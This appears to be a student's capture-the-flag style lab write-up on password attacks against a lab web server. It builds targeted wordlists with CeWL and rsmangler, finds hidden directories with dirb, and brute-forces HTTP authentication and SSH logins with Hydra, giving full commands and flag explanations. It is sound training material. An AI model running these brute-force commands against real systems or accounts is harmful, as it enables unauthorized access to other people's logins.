## Password Guessing
### CEWL 
> Objective: Use CEWL to create a custom wordlist for the shire bio pages of Frodo, Pippin, Bilbo, and Samwise from http://10.0.5.21. 

1. To get all of the words off of the target site I used the command: 
    - ```cewl -d 1 -m 3 -w samwise.big.txt http://10.0.5.21/bios/samwise```
        - ```-d```: depth to spider to, default is 2 
        - ```-m```: minimum word length 
        - ```-w```: Write the output to the file 

2. From the large list of words from the website, we were told that the password is most likely a proper noun, so I grepped for any word that was uppercase using: 
    - ```grep -Po "[A-Z]+\w*" samwise.big.txt >> samwise.small.txt```
3. Finally, I went into the file using vi and removed anything that wasn't a proper noun, such as words like the, and, is, from, etc. 

### Rsmangler 
> Objective: Run rsmangler on each list you created for the users. Mangle it to include leet speak, numbers, years, mix case, special characters, etc. 

1. To mangle the words the command I used was: 
    -  ```rsmangler --file bilbo.small.txt -m 9 -x 12 -l -s -e -i -p -u -a --output bilbo.mangled.txt```
        - ```--file```: the input file 
        - ```-m ```: minimum word length 
        - ```-x``: maximum word length 
        - ```-l```: lowercase the word
        - ```-s```: swap the case of the word 
        - ```-e```: add ed to the end of the word
        - ```-i``: add ing to the end of the word 
        - ```-p```: permutate all the words
        - ```-u```: uppercase the word
        - ```-a```: create an acronym based on all the words
        - ```--output```: the output file

2. Now you should have a large text file of all long list of mangled words to guess passwords from. To find the word count of these lists you can use: ```wc -l filename.txt```

### Dirb 
> Dirb allows you to find hidden directories on a site. Since our target was a website, we used dirb to spot any protected directories. 

- The command to find hidden directories was: ```dirb http://10.0.5.21/ -r``` 
    - ```-r```: Turns off recursion

## Password Cracking 

### Hydra 
> Used to bypass authentication on the protected directory for 3 of the shire staff. As well as, brute-force the ssh passwords for 3 of the shire staff. 

1. To bypass authentication on the protected directory I used the following command: 
    - ```hydra -l samwise -P samwise.mangled.txt -s 80 -f 10.0.5.21 http-get /admin/```
        - ```-l```: specifies a username 
        - ```-P```: specifies a wordlist of passwords 
        - ```-s```: specifies the port number 
        - ```-f```: exit when a login/pass pair is found

2. Brute-force ssh connection use the following command: 
    - ```hydra -l samwise.gamgee -P samwise.mangled.txt 10.0.5.21 -t 4 ssh```
        - ```-l```: specifies a username
        - ```-P```: specifies a wordlist of passwords
        - ```-t```: run tasks number of connects in parallel per target 